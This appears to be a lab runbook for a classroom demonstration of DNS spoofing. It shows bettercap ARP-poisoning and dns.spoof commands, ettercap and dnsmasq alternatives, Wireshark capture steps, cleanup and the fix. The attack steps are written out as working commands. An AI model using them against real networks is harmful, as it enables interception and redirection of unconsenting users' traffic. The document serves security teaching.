# DNS-spoof attack runbook (Attack 2)

Run on the **attacker** machine against **client B** (the victim that reaches
the server *by name*). This is a **separate** attack from the ARP MITM in
`attack-runbook.md`. Read `ethics-banner.md` to the jury first.

> **Why this attack needs a name.** The graded clients connect to the server
> by raw IP, so there is no DNS lookup to attack (see
> `docs/dns-spoofing-decision.md`). DNS spoofing is demonstrated here as an
> *additional* attack against a client that uses the hostname
> **`race.hq.lab`**. One machine (client B) must be configured to use that
> name — step 1 below.

## 0. Facts to gather

```bash
export SERVER_IP=192.168.100.10     # HQ race-control (real)
export ATTACKER_IP=192.168.100.150  # THIS machine's intnet IP (ip a show enp0s8)
export VICTIM_B_IP=192.168.100.102  # client B, the DNS-spoof victim
export IFACE=enp0s8
export HOSTNAME=race.hq.lab
```

## 1. Make client B use the hostname (once, on client B)

DNS spoofing only bites a client that *resolves a name*. Give client B a name
to resolve. Two options — pick one:

- **Point client B at a lab resolver** (most realistic): set client B's DNS
  server to a resolver you control that normally answers `race.hq.lab` →
  `192.168.100.10`. The spoof then races/overrides that answer.
- **Simplest for a demo**: on client B, confirm it has NO static
  `race.hq.lab` entry (so it must query DNS):
  ```bash
  # on client B — make sure it is NOT already hardcoded
  grep race.hq.lab /etc/hosts || echo "good: no static entry, it will query DNS"
  ```
  Client B then browses `http://race.hq.lab:8080` and relies on a DNS answer,
  which the attacker forges.

> Do **not** put `race.hq.lab` in client B's `/etc/hosts` pointing at the real
> server — that defeats the demo (no query to spoof). Revert any lab resolver
> change in cleanup (step 6).

## 2. Enable IP forwarding (same as Attack 1)

```bash
sudo sysctl -w net.ipv4.ip_forward=1
```

## 3. Start Wireshark, filtered to DNS

```bash
sudo wireshark -i $IFACE &
```
Display filter once capturing:
```
dns and dns.qry.name == "race.hq.lab"
```

## 4. Launch bettercap: ARP-position client B, then DNS-spoof the name

bettercap's `dns.spoof` reuses the ARP-poison position, so it poisons first,
then answers the forged name.

```bash
sudo bettercap -iface $IFACE
```

Inside the bettercap prompt:

```
set arp.spoof.targets 192.168.100.102
set arp.spoof.fullduplex true
arp.spoof on

set dns.spoof.domains race.hq.lab
set dns.spoof.address 192.168.100.150
set dns.spoof.all true
dns.spoof on
```

- `dns.spoof.domains` — only `race.hq.lab` is forged; everything else resolves
  normally (keep the blast radius to the one name you are demonstrating).
- `dns.spoof.address` — **the attacker's own IP** (`$ATTACKER_IP`). The victim
  will connect here believing it is HQ.
- `dns.spoof.all true` — answer even queries not strictly addressed to us
  (needed when the victim uses a real upstream resolver).

## 5. From client B, resolve + visit the name

```bash
# on client B
dig +short race.hq.lab            # should return the ATTACKER's IP, not .10
curl -v http://race.hq.lab:8080/  # connects to the attacker, not HQ
```

Show in Wireshark: the `dns.qry.name == "race.hq.lab"` query, and the
**forged A-record answer** carrying the attacker's IP. That packet is the
proof — capture it as:

- `dashboard/assets/evidence/17-dns-spoof-answer.png` — the forged DNS answer
- `dashboard/assets/evidence/18-dns-redirect.png` — client B's `dig`/`curl`
  landing on the attacker's IP

Drop both into `dashboard/assets/evidence/` and the keynote's **DNS Evidence**
slide fills in automatically.

## 6. Cleanup — every time

Inside bettercap:
```
dns.spoof off
arp.spoof off
```
exit bettercap, then:
```bash
sudo sysctl -w net.ipv4.ip_forward=0
```
Revert any DNS/resolver change you made on client B in step 1. Confirm client
B resolves `race.hq.lab` to the **real** server (or fails to resolve) again.

## What this proves (and what it does not)

- A forged DNS answer in the capture proves the **name was spoofed** and the
  victim was pointed at the attacker.
- It does **not**, by itself, prove credential theft — that would need the
  attacker to also serve a convincing login page and the victim to submit to
  it. Keep the claim to what the capture shows: *name hijack → victim connects
  to the attacker.* The fix (TLS cert validation / DNSSEC) is on the slide.

---

## Alternatives to bettercap (if you prefer)

- **Ettercap**: add `race.hq.lab A 192.168.100.150` to `/etc/ettercap/etter.dns`,
  then `sudo ettercap -T -i $IFACE -M arp:remote -P dns_spoof /$VICTIM_B_IP// //`.
- **dnsmasq rogue resolver**: run `dnsmasq` with
  `address=/race.hq.lab/192.168.100.150` and point client B's resolver at this
  machine. Closer to an "authoritative lie"; needs client B's resolver changed
  and reverted.
